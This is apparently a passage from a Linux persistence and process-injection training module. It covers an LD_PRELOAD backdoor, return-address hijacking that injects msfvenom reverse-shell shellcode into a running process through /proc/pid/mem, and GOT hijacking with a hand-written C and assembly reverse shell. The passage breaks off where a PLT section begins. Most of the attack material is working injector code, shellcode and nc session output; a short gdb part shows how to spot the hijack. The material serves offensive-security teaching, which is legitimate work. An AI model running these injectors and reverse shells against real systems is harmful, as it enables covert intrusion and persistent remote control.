Connection received on 10.129.201.127 46522

_apt@ubuntu:/home/lab_adm/PANIX$ id
id
uid=105(_apt) gid=65534(nogroup) groups=65534(nogroup)
```

Reading the contents of `/etc/ld.so.preload` reveals the path to the backdoor that was appended to the file:

```shell
lab_adm@ubuntu:~$ sudo cat /etc/ld.so.preload 

/lib/preload_backdoor.so
```

Using `ldd`, we can see that `preload.backdoor.so` is now listed among the libraries preloaded into any newly executed process; however, only the `apt` process will trigger the library's payload. This exception is enforced within the shared library itself:

```shell
root@ubuntu:~# ldd /usr/bin/apt

        linux-vdso.so.1 (0x00007ffd89da8000)
        /lib/preload_backdoor.so (0x00007fcaa4ed1000)
        libcap.so.2 => /lib/x86_64-linux-gnu/libcap.so.2 (0x00007fcaa4ebe000)
		<SNIP>

root@ubuntu:~# ldd /usr/bin/apt

        linux-vdso.so.1 (0x00007ffc2b3e3000)
        /lib/preload_backdoor.so (0x00007f0272e1f000)  <----
		<SNIP>
```

To undo all changes made by `panix.sh` and remove `/lib/preload_backdoor.so`, we need to run the following command:

```shell
root@ubuntu:~# ./panix.sh --revert ld-preload 

################## [+] Reverting ld-preload module... ##################

[+] Removing /lib/preload_backdoor.so from /etc/ld.so.preload...
[+] Removed entry from /etc/ld.so.preload.
[+] Removing malicious shared library /lib/preload_backdoor.so...
[+] Removed /lib/preload_backdoor.so.
[+] Removing temporary directory /tmp/preload...
[+] Removed /tmp/preload.
[!] Note: The backdoor may still be active in your current session.
[!] Please restart your shell session to fully disable the backdoor.
[!] Run 'exec bash' to start a new shell session.
```

[This article by ESET Research](https://www.welivesecurity.com/en/eset-research/unveiling-wolfsbane-gelsemiums-linux-counterpart-to-gelsevirine/) on [Gelsemium](https://malpedia.caad.fkie.fraunhofer.de/actor/gelsemium)'s WolfsBane malware details how the suspected Chinese APT group abuses dynamic linker hijacking via the `ld.so.preload` mechanism to deploy a modified [BEURK](https://github.com/unix-thrust/beurk) userland rootkit for persistent cyberespionage on Linux systems. After gaining root access through the "cron" dropper, it places a malicious shared library disguised as the legitimate `/usr/lib/libselinux.so`, mimicking the SELinux enforcement library, to hook standard C functions like `open`, `stat`, `readdir`, and `access`; adds this path to `/etc/ld.so.preload` to force early loading into all new processes ahead of genuine libraries; and configures the hooks to filter filesystem queries, concealing hardcoded malware artifacts such as the "udevd" backdoor and "kde" launcher binaries from detection tools. It also disables [SELinux](https://fr.wikipedia.org/wiki/SELinux) enforcement to prevent interference, enabling the backdoor's embedded plugins (e.g., for UDP/HTTPS C&C communication) to execute commands, exfiltrate credentials and files, and maintain long-term access without reboots.


# Return Address Hijacking - T1574
---

<div class="card bg-light">
    <div class="card-body">
         <p class="mb-0">Please use the target system spawned in the <strong>previous section</strong>. If you haven't already, go back and click "<code>Click here to spawn the target system!</code>". Then SSH into that Target IP using the provided credentials. The vast majority of actions and commands covered from this point until the end of the section can be performed inside that spawned target, which offers a more comprehensive grasp of the topics presented.</p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **ret_hijack.c**: `/home/lab_adm/htb/ret_hijack/ret_hijack.c`
- **ret_hijack**: `/home/lab_adm/htb/ret_hijack/ret_hijack`

---

In this section, we will implement, in a simple and comprehensive way, a technique to inject and execute shellcode in a third-party process by hijacking its return address on the call stack so that the currently executing function returns to the `shellcode's address` and causes its execution instead of returning to its legitimate caller. This technique will allow us to hijack the execution flow of a third-party process, for example, to achieve persistence or for post-exploitation tasks. It is analogous to a basic buffer overflow exploit: the principle is the same, namely overwriting the return address (through a vulnerability) to redirect execution to a shellcode if the stack is executable. However, in our case, we will redirect the target process's execution flow to shellcode previously injected into its virtual address space. We will implement this technique step by step. All code shown here is contained in the source file `/home/lab_adm/htb/ret_addr/ret_addr.c`.

First, we implement the `memwrite` function, which writes into the memory of a remote process identified by its PID via `procfs`, i.e., via `/proc/<pid/self>/mem`. The function opens the target's `/proc/<pid>/mem`, obtains a file descriptor, and uses `pwrite` to copy specific bytes from `src` into the target process's virtual address stored in `addr`. This function will later allow us to write the shellcode into the target process's address space and to overwrite its return address, which we will also gather from `procfs` (`/proc/<pid>/mem`).

```c
void memwrite(pid_t pid, void *addr, const void *ptr, size_t len) {
    char path[32];
    snprintf(path, sizeof(path), "/proc/%d/mem", pid);
    int fd = open(path, O_RDWR);
    if (fd == -1) return;
    pwrite(fd, ptr, len, (off_t)(uintptr_t)addr);
    close(fd);
}
```

As explained earlier in the module, `/proc/self/syscall` (or `/proc/<pid>/syscall`) exposes a set of fields and addresses that describe the current system call context, including the stack pointer address, which is the eighth of the nine values in the pseudo-file. The `get_stack_pointer` function is responsible for retrieving this stack pointer value using that method.

```c
uintptr_t get_stack_pointer(pid_t pid) {
    char path[32];
    snprintf(path, sizeof(path), "/proc/%d/syscall", pid);
    FILE *f = fopen(path, "r");
    if (!f) return 0;
    uintptr_t sp;
    fscanf(f, "%*x %*x %*x %*x %*x %*x %*x %lx %*x", &sp);
    fclose(f);
    return sp;
}
```

We need to inject shellcode into a memory region that has execute permission. Because regions that are both writable and executable are rare in a process, we can instead target a region with read and execute permissions, which are more common, and write into it via `/proc/<pid>/mem`. The `find_executable_region` function scans `/proc/<pid>/maps` for a private memory region with read and execute permissions (`r-xp`).

```c
uintptr_t find_executable_region(pid_t pid) {
    char path[32];
    snprintf(path, sizeof(path), "/proc/%d/maps", pid);
    FILE *f = fopen(path, "r");
    if (!f) return 0;
    
    char line[256];
    while (fgets(line, sizeof(line), f)) {
        uintptr_t begin, end;
        char perm[5];
        if (sscanf(line, "%lx-%lx %4s", &begin, &end, perm) == 3 && 
            !strcmp(perm, "r-xp") && !strstr(line, "libc")) {
            fclose(f);
            return begin;
        }
    }
    fclose(f);
    return 0;
}
```

The return address overwrite is performed by the `overwrite_return_address` function, which first stops the target process with `SIGSTOP`, writes the shellcode to the specified address in the process's memory, reads the process's stack pointer, and if successful, overwrites the value at the stack pointer with the shellcode address before resuming the process with `SIGCONT`:

```c
int overwrite_return_address(pid_t pid, uintptr_t shellcode_addr, const void *shellcode, size_t shellcode_len) {
    
    if (kill(pid, SIGSTOP) != 0) return -1;
    
    memwrite(pid, (void *)shellcode_addr, shellcode, shellcode_len);
    
    uintptr_t sp = get_stack_pointer(pid);
    if (!sp) {
        kill(pid, SIGCONT);
        return -1;
    }
    
    memwrite(pid, (void *)sp, &shellcode_addr, sizeof(uintptr_t));
    
    kill(pid, SIGCONT);
    return 0;
}
```

Let's now generate the reverse shell shellcode using `msfvenom`, which will later be injected into a victim process.

```shell
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.129.201.127 LPORT=4444 -f c

unsigned char buf[] = 
"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05\x48\x97"
"\x48\xb9\x02\x00\x11\x5c\x0a\x81\xc9\x7f\x51\x48\x89\xe6"
"\x6a\x10\x5a\x6a\x2a\x58\x0f\x05\x6a\x03\x5e\x48\xff\xce"
"\x6a\x21\x58\x0f\x05\x75\xf6\x6a\x3b\x58\x99\x48\xbb\x2f"
"\x62\x69\x6e\x2f\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48"
"\x89\xe6\x0f\x05";

```

Now that we have the shellcode, we assemble `main` to first locate an executable region in the victim process's memory mappings, inject the shellcode there, and invoke `overwrite_return_address` to replace the return address so that the process's control flow is redirected to the shellcode. 

```c
int main(int argc, char *argv[]) {
    
    if (argc != 2) return 1;
    
    pid_t pid = atoi(argv[1]);
    
    uintptr_t code_region = find_executable_region(pid);
    if (!code_region) return 1;
    
    uintptr_t shellcode_addr = code_region + 0x1000;
    
    unsigned char shellcode[] = 
        "\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05\x48\x97"
        "\x48\xb9\x02\x00\x11\x5c\x0a\x81\xc9\x7f\x51\x48\x89\xe6"
        "\x6a\x10\x5a\x6a\x2a\x58\x0f\x05\x6a\x03\x5e\x48\xff\xce"
        "\x6a\x21\x58\x0f\x05\x75\xf6\x6a\x3b\x58\x99\x48\xbb\x2f"
        "\x62\x69\x6e\x2f\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48"
        "\x89\xe6\x0f\x05";

    return overwrite_return_address(pid, shellcode_addr, shellcode, sizeof(shellcode)) != 0;
}
```

We can then compile the hijacker using `gcc`, in a separate terminal, without any particular options and then execute it. Here, we target a running dummy `ping` process. This technique can be applied to any running process, as root privileges are required to perform the injection.

```shell
lab_adm@ubuntu:~$ ping localhost

PING localhost (127.0.0.1) 56(84) bytes of data.
64 bytes from localhost (127.0.0.1): icmp_seq=1 ttl=64 time=0.012 ms
64 bytes from localhost (127.0.0.1): icmp_seq=2 ttl=64 time=0.041 ms
64 bytes from localhost (127.0.0.1): icmp_seq=3 ttl=64 time=0.040 ms
```

Once the hijacker runs against the `ping` process, `ping`'s execution flow is immediately corrupted and redirected to the injected shellcode, which causes the process to establish a reverse shell that connects back to the listener on the specified port.

```shell
lab_adm@ubuntu:~/htb/ret_hijack$ gcc ./ret_hijack.c -o ret_hijack

lab_adm@ubuntu:~/htb/ret_hijack$ sudo ./ret_hijack $(pidof ping)
```

Subsequently, in a separate terminal, a reverse shell connection was successfully established.

```shell
lab_adm@ubuntu:~$ nc -nvlp 4444 nc -nlvp 4444

Connection received on 10.129.201.127 42822
id
uid=1000(lab_adm) gid=1000(lab_adm) groups=1000(lab_adm),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),116(lxd)
```


# Global Offset Table (GOT) Hijacking - T1574
---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the targutet system!</code>". 
				   Then, let's SSH into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **got_hijack.c**: `/home/lab_adm/htb/got_hijack/got_hijack.c`
- **got_hijack**: `/home/lab_adm/htb/got_hijack/got_hijack`
- **reverse_shell_stub.S**: `/home/lab_adm/htb/got_hijack/reverse_shell_stub.S`

---

In this section, we will create a payload that enables stealthy code execution by hijacking an address in the GOT (Global Address Table). This technique consists of `overwriting a GOT entry` with a payload's address so that the payload runs instead of the original function body.

---

### Crafting an Assembly Payload that Establishes a Reverse Shell

First, we will develop our payload in assembly, which will be a reverse shell. The following code demonstrates how to implement a reverse shell in C.

```c
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <stdlib.h>

int main() {

    int sockfd = socket(AF_INET, SOCK_STREAM, 0);
    if (sockfd < 0) {
        exit(1); // Error handling
    }

    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(4444); // Port 4444 in network byte order
    inet_pton(AF_INET, "10.129.201.127", &addr.sin_addr); // IP address

    if (connect(sockfd, (struct sockaddr*)&addr, sizeof(addr)) < 0) {
        exit(1); // Error handling
    }

    for (int i = 0; i < 3; i++) {
        if (dup2(sockfd, i) < 0) {
            exit(1); // Error handling
        }
    }

    char *shell = "/bin/sh";
    char *args[] = {shell, NULL};
    execve(shell, args, NULL);

    exit(1);
}
```

Let's explain the use of network-related functions to establish a TCP connection to a remote host.

- `socket()` creates a new TCP socket.
- `connect()` establishes a connection from the socket to a specific remote host whose IP address and port are stored in a structure of type `sockaddr_in`.
- Upon connection establishment, `dup2()` performs the redirection of the standard input, output, and error to the socket, redirecting them to the remote host.
- Finally, `execve()` replaces the current process with a new `/bin/bash` one. 

We will achieve the same result, but in assembly, using only these four functions. First, we will need the little-endian hexadecimal form of the IP address to which the connection will be redirected. We can use the following command to generate the specific IP address in little-endian hexadecimal format using `awk`:

```shell
lab_adm@ubuntu:~$ echo "10.129.201.127" | awk -F. '{printf "0x%02x%02x%02x%02x\n",$4,$3,$2,$1}'

0x7fc9810a
```

We also need to convert the TCP port, in our example, `4444`, to its hexadecimal value in little-endian format. We can do so as follows:

```shell
lab_adm@ubuntu:~$ printf "0x%04x\n" $(( (4444<<8 & 0xff00) | (4444>>8 & 0xff) ))

0x5c11
```

We previously stated that our payload must remain `non-intrusive` and execute in a way that ensures the original function, whose GOT entry is hijacked, is still called afterward, allowing it to run normally. This approach maximizes the payload's stealth by avoiding any interference with the program’s execution.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">All of the assembly code shown here is contained in the file <code>/home/lab_adm/htb/got_hijack/reverse_shell_stub.S</code>.</p>
    </div>
</div>

At the beginning of the stub forming our reverse shell payload, we will store all registers by pushing them onto the stack using the `push` instruction. We specifically save crucial registers involved in the calling convention (`RSI`, `RDI`, `RDX`, `RCX`) that we will manipulate, as well as those that are manipulated and/or altered by system calls, notably `RAX` and `R11`. Since the payload will invoke system calls directly, the stub's `prologue` must save the following registers:

```nasm
BITS 64
global stub

section .text
stub:
    push rax
    push rcx
    push rdx
    push rsi
    push rdi
    push r11
```

Then, after clearing the needed registers, we set up and perform a `socket` syscall whose ID is `41`, in order to create a new TCP socket. The `socket` system call returns the socket file descriptor in `RAX`, which we swap with `RDI`. 

```nasm
    ; socket syscall (41): socket(AF_INET, SOCK_STREAM, 0)
    xor rax, rax 	; RAX = 0
    mov rdi, rax 	; RDI = 0
    mov rsi, rdi 	; RSI = 0
    mov rdx, rsi
    add rax, 41
    add rdi, 2  	; AF_INET
    add rsi, 1  	; SOCK_STREAM
    syscall
    xchg rdi, rax  ; sockfd in rdi
```

Now, `RDI` holds our socket file descriptor. The next step is to trigger the `connect` syscall, which takes three parameters:

```c
int connect(int sockfd, const struct sockaddr *addr, socklen_t addrlen);
```

Thus, the first parameter is the socket file descriptor already stored in `RDI`, the second parameter (`RSI`) is a pointer to a [sockaddr](https://docs.huihoo.com/doxygen/linux/kernel/3.7/structsockaddr__in.html) structure, and the third parameter specifies the size of the address structure pointed to by `addr`. For an IPv4 socket, `struct sockaddr_in` is 16 bytes long, as shown below:

```c
struct sockaddr_in {
    sa_family_t     sin_family;     // AF_INET, 2 bytes = [RSP-0x8]
    in_port_t       sin_port;       // Port number, 2 bytes = [RSP-0x6]
    struct in_addr  sin_addr;       // IPv4 address, 4 bytes = [RSP-0x4]
  	char           sin_zero[8]; 	// 8 bytes padding
};
```

Thus, to set up the parameters for the `connect` system call, we first zero the relevant registers and push `RDX` onto the stack. This prepares the stack so that the value at the address pointed to by `RSP` (`[RSP]`) can be modified to construct the `sockaddr_in` structure, including the IP address, port, and address family, before setting `RSI` to point to this structure and `RDX` to the address length. We must also remember to set the system call ID for `connect` (42) in `RAX` before triggering the syscall.


```nasm
    ; connect syscall (42)
    xor rax, rax ; RAX = 0
    mov rsi, rax
    mov rdx, rsi 
    push rdx
    mov dword [rsp-4], 0x7fc9810a  ; The value that was previously returned by awk (0x0a81c97f in little endian memory order)
    mov word [rsp-6], 0x5c11  ; port 4444 (0x115c network byte order, stored as 0x5c11 in little endian)
    mov word [rsp-8], 0x2  ; AF_INET
    sub rsp, 8
    mov rsi, rsp  ; pointer to sockaddr_in
    add rdx, 16  ; addrlen = 16
    add rax, 42
    syscall
```

Then, in order to redirect the standard file descriptors, we initialize `R9` to zero and enter a loop that calls the `dup2` system call (`33`). In each iteration, `RAX` is set to 33, `RSI` is set to the current value of `R9`, and the syscall is triggered. We then increment `R9` and repeat the loop until all three standard descriptors (`stdin`, `stdout`, `stderr`) are redirected.

```nasm
    ; dup2 loop for stdin/stdout/stderr
    xor r9, r9
dup_loop:
    xor rax, rax
    add rax, 33  ; dup2 syscall
    mov rsi, r9
    syscall
    inc r9
    cmp r9, 3
    jne dup_loop
```

To execute a shell, we set `RAX` to the [execve](https://man7.org/linux/man-pages/man2/execve.2.html) syscall number (`59`), load the address of the `/bin/sh` string (declared below) into `RDI` with RIP-relative addressing, zero `RSI` and `RDX` for `argv` and `envp`, and then invoke `syscall` to replace the process image with the `shell`.

```nasm
    ; execve("/bin/sh", 0, 0)
    xor rax, rax
    add rax, 59  ; execve syscall
    lea rdi, [rel shell]
    xor rsi, rsi
    xor rdx, rdx
    syscall
```

At this point, the reverse shell should be established with the remote host. We can then restore all registers saved at the start of the payload. The following will be the stub's `epilogue`:

```nasm
    add rsp, 16  ; clean stack

    pop r11
    pop rdi
    pop rsi
    pop rdx
    pop rcx
    pop rax
    ret

section .rodata
shell: db "/bin/sh", 0
```

### Hijacking a GOT Entry

Now that our payload is in place, we can move on to the hijacker code, which will overwrite a function entry in its own GOT so that when that function is invoked, a reverse shell is launched stealthily without interfering with the original function call.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">All of the assembly code shown here is contained in the file <code>/home/lab_adm/htb/got_hijack/got_hijack.c</code>.</p>
    </div>
</div>

After including the necessary headers, we first inform the compiler that a symbol named `stub` exists externally in the assembly file we previously created, which will be linked into the program during compilation with `gcc`. This can be done using the `extern` keyword:

```c
extern void stub(void);
```

To write into the GOT table, we use `/proc/self/mem` directly; this lets us bypass possible restrictive protections on the memory region containing the GOT (e.g., when [RELRO](https://www.redhat.com/en/blog/hardening-elf-binaries-using-relocation-read-only-relro) is enabled) and avoid invoking sensitive syscalls that may be monitored, such as `mprotect` or `process_vm_writev`. As a reminder, this same technique also applies to writing into a remote process to which you have access to its `procfs`.

```c
void memwrite(void *addr, char *ptr, size_t len) {
    FILE *f = fopen("/proc/self/mem", "rb+");
    if (!f) { perror("fopen"); return; }
    if (fseek(f, (long)addr, SEEK_SET) != 0) { perror("fseek"); fclose(f); return; }
    if (fwrite(ptr, 1, len, f) != len) perror("fwrite");
    fclose(f);
}
```

`got_hijack.c` contains the following three functions, whose purpose we already covered earlier when parsing the PLT and GOT at runtime:


| Function            | Description                                                                                                                                                                                                                                                                                                            |
| ------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `get_base_addr`     | Opens `/proc/self/maps`, finds the mapping whose inode matches `/proc/self/exe`, and returns that mapping's `start address` as the runtime base of the executable.                                                                                                                         |
| `get_plt_section`   | Memory-maps the running ELF `/proc/self/exe`, reads the section headers and string table, locates the `.plt` section, and returns its memory address.                                                                                                                            |
| `resolve_addr`      | Calls `dladdr` on an address and returns the resolved symbol name if available; otherwise, returns NULL.                           


We move on to the most important part: here, we choose to hijack the GOT entry for `getpid`. Thus, the function scans the PLT for `x86_64 inconditional jump stubs`, computes the corresponding GOT slot, resolves the current function pointer to its symbol, and when it finds `getpid`, it overwrites the GOT entry with the address of `stub` via `/proc/self/mem`, resulting in redirecting future `getpid` calls to the stub. Take the time to carefully analyze what the function does and how it locates the unconditional jumps.

```c
void scan_plt_and_hijack_got(void *plt_addr, size_t bytes) {
    if (!plt_addr) { printf("no plt\n"); return; }

    unsigned char *p = (unsigned char*)plt_addr;
    size_t i = 0;
    int hooked = 0;

    while (i + 6 <= bytes) {
        if (p[i] == 0xFF && p[i+1] == 0x25) {
            int32_t rel = *(int32_t*)(p + i + 2);
            uintptr_t jmp_site = (uintptr_t)(p + i);
            uintptr_t got_slot = jmp_site + 6 + rel;

            uintptr_t func_ptr = *(uintptr_t*)got_slot;
            const char *sym = resolve_addr((void*)func_ptr);

            printf("jmpq at %p -> GOT slot %p -> target 0x%lx", (void*)jmp_site, (void*)got_slot, func_ptr);
            if (sym) printf(" (%s)", sym);
            printf("\n");

            if (sym && strcmp(sym, "getpid") == 0) {
                hooked++;
                void *stub_addr = (void*)stub;
                printf("[*] patching GOT slot %p -> %p\n", (void*)got_slot, stub_addr);
                uint64_t newval = (uint64_t)stub_addr;
                memwrite((void*)got_slot, (char*)&newval, sizeof(newval));
                printf("[+] patched\n");
            }
            i += 6;
        } else i++;
    }

    if (!hooked)
        printf("[!] no getpid PLT entry found/resolved yet.\n    (Call getpid() earlier to forcer lazy binding.)\n");
}
```

The main function is straightforward. It retrieves the address of the PLT section and then scans its first 1024 (0x400) bytes to locate the `getpid` function in order to redirect its GOT entry to point to the stub address. Then `main` calls the `getpid()` function, which appears to be a completely benign call but will actually trigger the execution of our stub and cause it to establish a reverse shell.

```c
int main(void) {
    
    void *plt = get_plt_section();
    printf(".plt section found at %p\n", plt);

    scan_plt_and_hijack_got(plt, 0x400);
    
    getpid();  // Triggers the reverse shell

    return 0;
}
```

Regarding compilation, we will first use `nasm` to assemble `reverse_shell_stub.S` into a 64-bit ELF object file named `reverse_shell_stub.o`. Then, we compile and link `got_hijack.c` with the object file `reverse_shell_stub.o`. We also must link against `libdl` with the `-ldl` option so the program can use `dlsym`. We will compile with eager binding (the default) so that all entries in the Global Offset Table (GOT) are resolved to function addresses at process startup, before `main` runs.


```shell
lab_adm@ubuntu:~/htb/got_hijack$ nasm -f elf64 reverse_shell_stub.S -o reverse_shell_stub.o

lab_adm@ubuntu:~/htb/got_hijack$ gcc ./got_hijack.c reverse_shell_stub.o -o got_hijack -ldl
```

After opening a listening port on 4444, we run `./got_hijack`. Since all symbols have already been resolved, `dlsym` locates the jump leading to the `getpid` function and patches its GOT entry to point to the stub address instead. 

```shell
lab_adm@ubuntu:~/htb/got_hijack$ ./got_hijack

.plt section found at 0x55800269d020
jmpq at 0x55800269d026 -> GOT slot 0x55800269ff30 -> target 0x0
jmpq at 0x55800269d030 -> GOT slot 0x55800269ff38 -> target 0x7f73aa26f280 (putchar)
jmpq at 0x55800269d040 -> GOT slot 0x55800269ff40 -> target 0x7f73aa26d420 (_IO_puts)
jmpq at 0x55800269d050 -> GOT slot 0x55800269ff48 -> target 0x7f73aa2cd0c0 (getpid)
[*] patching GOT slot 0x55800269ff48 -> 0x55800269d980
[+] patched
jmpq at 0x55800269d060 -> GOT slot 0x55800269ff50 -> target 0x7f73aa26add0 (fclose)
jmpq at 0x55800269d070 -> GOT slot 0x55800269ff58 -> target 0x7f73aa318c90 (__stack_chk_fail)
jmpq at 0x55800269d080 -> GOT slot 0x55800269ff60 -> target 0x7f73aa301ae0 (mmap64)
jmpq at 0x55800269d090 -> GOT slot 0x55800269ff68 -> target 0x7f73aa24ac90 (_IO_printf)
jmpq at 0x55800269d0a0 -> GOT slot 0x55800269ff70 -> target 0x7f73aa3dcde0 (dladdr)
jmpq at 0x55800269d0b0 -> GOT slot 0x55800269ff78 -> target 0x7f73aa2f7a20 (close)
jmpq at 0x55800269d0c0 -> GOT slot 0x55800269ff80 -> target 0x7f73aa26b630 (fgets)
jmpq at 0x55800269d0d0 -> GOT slot 0x55800269ff88 -> target 0x7f73aa36cdf0
jmpq at 0x55800269d0e0 -> GOT slot 0x55800269ff90 -> target 0x7f73aa2f66c0 (__xstat64)
jmpq at 0x55800269d0f0 -> GOT slot 0x55800269ff98 -> target 0x7f73aa24c270 (__isoc99_sscanf)
jmpq at 0x55800269d100 -> GOT slot 0x55800269ffa0 -> target 0x7f73aa2f6720 (__fxstat64)
jmpq at 0x55800269d110 -> GOT slot 0x55800269ffa8 -> target 0x7f73aa274310 (fseek)
jmpq at 0x55800269d120 -> GOT slot 0x55800269ffb0 -> target 0x7f73aa301b90 (__munmap)
jmpq at 0x55800269d130 -> GOT slot 0x55800269ffb8 -> target 0x7f73aa2f6f00 (__open64)
jmpq at 0x55800269d140 -> GOT slot 0x55800269ffc0 -> target 0x7f73aa26b910 (fopen)
jmpq at 0x55800269d150 -> GOT slot 0x55800269ffc8 -> target 0x7f73aa24b410 (perror)
jmpq at 0x55800269d160 -> GOT slot 0x55800269ffd0 -> target 0x7f73aa26c300 (fwrite)
jmpq at 0x55800269d170 -> GOT slot 0x55800269fff8 -> target 0x7f73aa22ff10 (__cxa_finalize)
-> calling getpid() now (should run stub if hooked)
```

The call to `getpid` then triggers the stub and establishes the reverse shell:

```shell
lab_adm@ubuntu:~$ nc -nlvp 4444

Listening on 0.0.0.0 4444
Connection received on 10.129.201.127 48038
id
uid=1000(lab_adm) gid=1000(lab_adm) groups=1000(lab_adm),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),116(lxd)
```

### GOT Section Inspection with GDB

Let's take a closer look at how we can use `gdb` to analyze a program's sections, particularly the GOT, to verify the integrity of the function addresses contained in the table.

First, we will load `got_hijack` under `gdb` in quiet mode. Then, we resume the process execution until the program waits for input, and we break into the debugger at this moment with `Ctrl+C`:

```shell
lab_adm@ubuntu:~$ gdb -q ./got_hijack

Reading symbols from ./got_hijack...
(No debugging symbols found in ./got_hijack)

(gdb) r
Starting program: /home/lab_adm/htb/got_hijack/got_hijack 
.plt section found at 0x555555555020
jmpq at 0x555555555026 -> GOT slot 0x555555557f28 -> target 0x0
jmpq at 0x555555555030 -> GOT slot 0x555555557f30 -> target 0x7ffff7e48280 (putchar)
jmpq at 0x555555555040 -> GOT slot 0x555555557f38 -> target 0x7ffff7e46420 (_IO_puts)
jmpq at 0x555555555050 -> GOT slot 0x555555557f40 -> target 0x7ffff7ea60c0 (getpid)
[*] patching GOT slot 0x555555557f40 -> 0x555555555980
[+] patched
jmpq at 0x555555555060 -> GOT slot 0x555555557f48 -> target 0x7ffff7e43dd0 (fclose)
jmpq at 0x555555555070 -> GOT slot 0x555555557f50 -> target 0x7ffff7ef1c90 (__stack_chk_fail)
<SNIP>

Program received signal SIGINT, Interrupt.
0x00007ffff7ed01f2 in __GI___libc_read (fd=0, buf=0x555555559890, nbytes=1024)
    at ../sysdeps/unix/sysv/linux/read.c:26
26      ../sysdeps/unix/sysv/linux/read.c: No such file or directory.
```

Next, we examine the program's section boundaries using the `main info sec` command, which is short for `maintenance info sections`. The program is currently executing, so we obtain the runtime addresses. We then locate the boundaries of the `.got` section, which in this case starts at address `0x555555557f18`.

```shell
(gdb) r
(gdb) main info sec
Exec file:
    `/home/lab_adm/htb/got_hijack/got_hijack', file type elf64-x86-64.
 [0]      0x5555555542a8->0x5555555542c4 at 0x000002a8: .interp ALLOC LOAD READONLY DATA HAS_CONTENTS
 [1]      0x5555555542c4->0x5555555542e8 at 0x000002c4: .note.gnu.build-id ALLOC LOAD READONLY DATA HAS_CONTENTS
 
 <SNIP>
 
 [20]     0x555555557d18->0x555555557f18 at 0x00002d18: .dynamic ALLOC LOAD DATA HAS_CONTENTS
 [21]     0x555555557f18->0x555555558000 at 0x00002f18: .got ALLOC LOAD DATA HAS_CONTENTS
 [22]     0x555555558000->0x555555558010 at 0x00003000: .data ALLOC LOAD DATA HAS_CONTENTS
 [23]     0x555555558010->0x555555558018 at 0x00003010: .bss ALLOC
 [24]     0x00000000->0x0000002b at 0x00003010: .comment READONLY HAS_CONTENTS
```

When examining the memory content at address `0x555555557f18`, we can distinguish the various GOT entries. Each line contains two entries. On the third line, we notice one address that doesn't share the same prefix as the others. While the other addresses (prefixed with `0x7ff`) are mapped within `libc`, the address `0x555555555980` is actually mapped within the executable itself, which makes it a suspicious entry within this context.

```shell
(gdb) x/30gx 0x555555557f18

0x555555557f18: 0x0000000000003d18      0x0000000000000000
0x555555557f28: 0x0000000000000000      0x00007ffff7e48280
0x555555557f38 <puts@got.plt>:  0x00007ffff7e46420      0x0000555555555980
0x555555557f48 <fclose@got.plt>:        0x00007ffff7e43dd0      0x00007ffff7ef1c90
0x555555557f58 <mmap@got.plt>:  0x00007ffff7edaae0      0x00007ffff7e23c90
0x555555557f68 <dladdr@got.plt>:        0x00007ffff7fb5de0      0x00007ffff7ed0a20
0x555555557f78 <fgets@got.plt>: 0x00007ffff7e44630      0x00007ffff7f45df0
0x555555557f88 <getchar@got.plt>:       0x00007ffff7e4d560      0x00007ffff7ecf6c0
0x555555557f98 <__isoc99_sscanf@got.plt>:       0x00007ffff7e25270      0x00007ffff7ecf720
0x555555557fa8 <fseek@got.plt>: 0x00007ffff7e4d310      0x00007ffff7edab90
0x555555557fb8 <open@got.plt>:  0x00007ffff7ecff00      0x00007ffff7e44910
0x555555557fc8 <perror@got.plt>:        0x00007ffff7e24410      0x00007ffff7e45300
0x555555557fd8: 0x0000000000000000      0x00007ffff7de5f90
0x555555557fe8: 0x0000000000000000      0x0000000000000000
0x555555557ff8: 0x00007ffff7e08f10      0x0000000000000000
```

We can see that the address of the hijacked GOT entry, here `0x555555557f40`, corresponds to that of `getpid` when resolving its symbol:

```shell
(gdb) info sym 0x555555557f40

getpid@got.plt in section .got of /home/lab_adm/htb/got_hijack/got_hijack
```

Disassembling the program memory at `0x0000555555555980` confirms the presence of the reverse shell payload stub to which the redirection is done. We must not forget to set the disassembly syntax to Intel in `gdb`:

```shell
(gdb) set disassembly-flavor intel 

(gdb) disas 0x0000555555555980
Dump of assembler code for function stub:
   0x0000555555555980 <+0>:     push   rax
   0x0000555555555981 <+1>:     push   rcx
   0x0000555555555982 <+2>:     push   rdx
   0x0000555555555983 <+3>:     push   rsi
   0x0000555555555984 <+4>:     push   rdi
   0x0000555555555985 <+5>:     push   r11
   0x0000555555555987 <+7>:     xor    rax,r
   
   <SNIP>
```


# Procedure Linkage Table (PLT) Hijacking - T1574
---

<div class="card bg-light">
    <div class="card-body">
         <p class="mb-0">Please use the target system spawned in the <strong>previous section</strong>. If you haven't already, go back and click "<code>Click here to spawn the target system!</code>". Then SSH into that Target IP using the provided credentials. The vast majority of actions and commands covered from this point until the end of the section can be performed inside that spawned target, which offers a more comprehensive grasp of the topics presented.</p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **plt_hijack.c**: `/home/lab_adm/htb/plt_hijack/plt_hijack.c`
- **plt_hijack**: `/home/lab_adm/htb/plt_hijack/plt_hijack`

---

In this section, we will see how to implement a second stealthy code injection technique that still hijacks the execution flow during function resolution, but this time by `directly attacking the PLT`. The injector will not overwrite the GOT entry as shown before; instead, it hijacks the unconditional jump at the PLT level so that execution transfers directly to the payload. 

